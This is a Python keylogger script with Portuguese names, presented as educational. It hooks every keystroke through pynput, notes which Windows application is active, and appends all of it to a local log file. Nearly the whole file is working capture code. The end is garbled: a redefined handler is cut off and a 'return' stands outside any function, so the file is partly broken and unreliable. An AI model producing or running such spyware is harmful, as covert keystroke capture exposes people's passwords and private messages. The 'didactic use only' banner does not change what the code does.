#KEYLOGGER

import os
import datetime
import sys
from pynput import keyboard
import psutil
import ctypes

NOME_ARQUIVO_LOG = "log_keylogger.txt"
PASTA_SCRIPT = os.path.dirname(os.path.abspath(__file__))
CAMINHO_LOG = os.path.join(PASTA_SCRIPT, NOME_ARQUIVO_LOG) 

app_atual = "Desconhecido"
teclas_pressionadas = set()

def banner_educacional():
    print("\n" + "==" * 60)
    print("☢️ KEYLOGGER EDUCACIONAL - USO DIDATICO APENAS ☢️")
    print("==" * 60)
    print(" 📚 Objetivo : Demonstrar riscos de segurança digital")
    print(" 🔒 Alcance : Apenas esta máquina, sem envio de dados")
    print(" 📁 Log salvo: log_keylogger.txt (mesma pasta)")
    print(" ⛔ Parar : Pressione CTRL + ESC")
    print("==" * 60)
    print(f" › Iniciando em: {datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')}")
    print("==" * 60 + "\n")

def obter_app_ativo():
    try:
        if sys.platform == "win32":
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            pid = ctypes.c_ulong()
            ctypes.windll.user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
            processo = psutil.Process(pid.value)
            return processo.name().replace(".exe", "")
    except Exception:
        pass
    return "Desconhecido"

def registrar(mensagem: str):
    agora = datetime.datetime.now().strftime("%H:%M:%S")
    linha = f"[{agora}] {mensagem}"
    print(linha)
    with open(CAMINHO_LOG, "a", encoding="utf-8") as f:
        f.write(linha + "\n")

TECLAS_ESPECIAIS = {
    keyboard.Key.space      : "ESPAÇO",
    keyboard.Key.enter      : "ENTER",
    keyboard.Key.backspace  : "BACKSPACE",
    keyboard.Key.tab        : "TAB",
    keyboard.Key.shift      : "SHIFT",
    keyboard.Key.ctrl_l     : "CTRL (esquerdo)",
    keyboard.Key.alt_l      : "ALT (esquerdo)",
    keyboard.Key.caps_lock  : "CAPS LOCK",
    keyboard.Key.esc        : "ESC",
    keyboard.Key.delete     : "DELETE",
    keyboard.Key.up         : "↑ (cima)",
    keyboard.Key.down       : "↓ (baixo)",
    keyboard.Key.left       : "← (esquerda)",
    keyboard.Key.right      : "→ (direita)",
}

def ao_pressionar(tecla):
    global app_atual
    teclas_pressionadas.add(tecla)

    if (keyboard.Key.ctrl_l in teclas_pressionadas or
        keyboard.Key.ctrl_r in teclas_pressionadas) and \
        keyboard.Key.esc in teclas_pressionadas:
        registrar("⛔ Keylogger encerrado pelo usuario (CTRL + ESC)")
        return False

    app_novo = obter_app_ativo()
    if app_novo != app_atual:
        app_atual = app_novo
        registrar(f"📱 App ativo → [{app_atual}]")

    if hasattr(tecla, "char") and tecla.char is not None:
        registrar(f"⌨️ Tecla normal → '{tecla.char}'    App: {app_atual}")
    else:
        nome = TECLAS_ESPECIAIS.get(tecla, str(tecla).replace("Key.", "").upper())
        registrar(f"🔑 Tecla especial → [{nome}]   App: {app_atual}")

def ao_soltar(tecla):
    try:
        teclas_pressionadas.discard(tecla)
    except Exception:
        pass

banner_educacional()

with keyboard.Listener(
    on_press   = ao_pressionar,
    on_release = ao_soltar
) as listener:
    listener.join()

total_teclas = 0 
def ao_pressionar(tecla):
    global app_atual, total_teclas
    
    total_teclas += 1
    teclas_pressionadas.add(tecla)

if (keyboard.Key.ctrl_l in teclas_pressionadas or
    keyboard.Key.ctrl_r in teclas_pressionadas) and  \
    keyboard.Key.esc in teclas_pressionadas:

    registrar(f" 💻 total de teclas pressionadas nesta sessao: {total_teclas}")
    registrar("⛔ keylogger encerrado pelo usuario (ctrl + esc)")
    return False 
